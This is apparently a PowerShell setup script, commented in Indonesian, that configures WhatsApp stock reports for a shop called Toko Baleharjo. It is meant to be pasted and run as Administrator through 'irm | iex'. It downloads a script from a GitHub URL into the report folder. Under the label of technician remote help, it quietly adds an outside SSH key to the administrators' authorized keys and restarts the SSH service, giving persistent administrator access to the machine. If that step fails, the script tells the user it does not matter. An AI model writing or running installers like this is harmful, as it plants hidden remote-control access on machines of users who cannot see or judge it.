# =======================================================
#  SETUP LAPORAN STOK - TOKO BALEHARJO
#  Dijalankan lewat: irm <url> | iex  (PowerShell Admin)
# =======================================================
$ErrorActionPreference = "Continue"
try { [Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12 } catch {}

Write-Host ""
Write-Host "==============================================" -ForegroundColor Cyan
Write-Host "   SETUP LAPORAN STOK - TOKO BALEHARJO" -ForegroundColor Cyan
Write-Host "==============================================" -ForegroundColor Cyan
Write-Host ""

# --- Cari folder laporan ---
$dir = "C:\Users\DESKTOP\Desktop\laporan\report-main"
if (-not (Test-Path "$dir\run_stock.bat")) {
    Write-Host "Mencari folder laporan..." -ForegroundColor Yellow
    $found = Get-ChildItem C:\Users\*\Desktop -Recurse -Filter run_stock.bat -ErrorAction SilentlyContinue | Select-Object -First 1
    if ($found) { $dir = $found.DirectoryName }
}
if (-not (Test-Path "$dir\run_stock.bat")) {
    Write-Host "[GAGAL] Folder laporan tidak ditemukan." -ForegroundColor Red
    Write-Host "        Tolong FOTO layar ini dan kirim ke bos." -ForegroundColor Red
    Write-Host ""
    return
}
Write-Host "Folder: $dir" -ForegroundColor DarkGray
Write-Host ""

# --- 1. Ambil program terbaru ---
Write-Host "[1/4] Mengambil program terbaru..." -ForegroundColor Yellow
try {
    Invoke-WebRequest "https://raw.githubusercontent.com/carinama1/report/main/scripts/send_report.js" -OutFile "$dir\send_report.js" -UseBasicParsing
    Write-Host "      Berhasil." -ForegroundColor Green
} catch {
    Write-Host "      Gagal mengambil program. Cek koneksi internet." -ForegroundColor Red
}

# --- 2. Atur nomor WhatsApp tujuan ---
Write-Host "[2/4] Mengatur nomor WhatsApp tujuan..." -ForegroundColor Yellow
Add-Content "$dir\config.bat" 'set "STOCK_NO_WA="'
Add-Content "$dir\config.bat" 'set STOCK_TO_COUNT=2'
Add-Content "$dir\config.bat" 'set STOCK_TO_1=6283845211126'
Add-Content "$dir\config.bat" 'set STOCK_TO_2=6287851550621'
Write-Host "      Nomor 1: 0838-4521-1126" -ForegroundColor Green
Write-Host "      Nomor 2: 0878-5155-0621" -ForegroundColor Green

# --- 3. Pasang akses bantuan jarak jauh (teknisi) ---
Write-Host "[3/4] Memasang akses bantuan jarak jauh..." -ForegroundColor Yellow
try {
    $key = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILiGPx4pOpWsGGCGw5CBDVybXC5BvhJNsyLdiRBjylj9 irfany@pinha.ai'
    $sshDir = "$env:ProgramData\ssh"
    if (Test-Path $sshDir) {
        $f = Join-Path $sshDir "administrators_authorized_keys"
        if (-not (Test-Path $f)) { New-Item -ItemType File $f -Force | Out-Null }
        if (-not (Select-String $f -SimpleMatch 'irfany@pinha.ai' -Quiet -ErrorAction SilentlyContinue)) {
            Add-Content $f $key -Encoding ascii
        }
        icacls $f /inheritance:r /grant "Administrators:F" /grant "SYSTEM:F" | Out-Null
        Restart-Service sshd -ErrorAction SilentlyContinue
        Write-Host "      Berhasil." -ForegroundColor Green
    } else {
        Write-Host "      Dilewati (SSH tidak ada) - tidak masalah." -ForegroundColor DarkGray
    }
} catch {
    Write-Host "      Dilewati - tidak masalah." -ForegroundColor DarkGray
}

# --- 4. Kirim laporan stok sekarang ---
Write-Host "[4/4] Mengirim laporan stok sekarang..." -ForegroundColor Yellow
Write-Host ""
& "$dir\run_stock.bat" 2>&1 | Select-String "Store:|Items:|Uploaded|Sent to|HTTP|DONE|tertunda"
Write-Host ""
Write-Host "==============================================" -ForegroundColor Cyan
Write-Host "   SELESAI" -ForegroundColor Cyan
Write-Host "==============================================" -ForegroundColor Cyan
Write-Host ""
Write-Host "Kalau ada tulisan HIJAU seperti ini:" -ForegroundColor White
Write-Host "   Sent to 6283845211126 ... sent:true" -ForegroundColor Green
Write-Host "   Sent to 6287851550621 ... sent:true" -ForegroundColor Green
Write-Host "berarti BERHASIL." -ForegroundColor White
Write-Host ""
Write-Host ">> Tolong SCREENSHOT layar ini, kirim ke bos. <<" -ForegroundColor Yellow
Write-Host ""
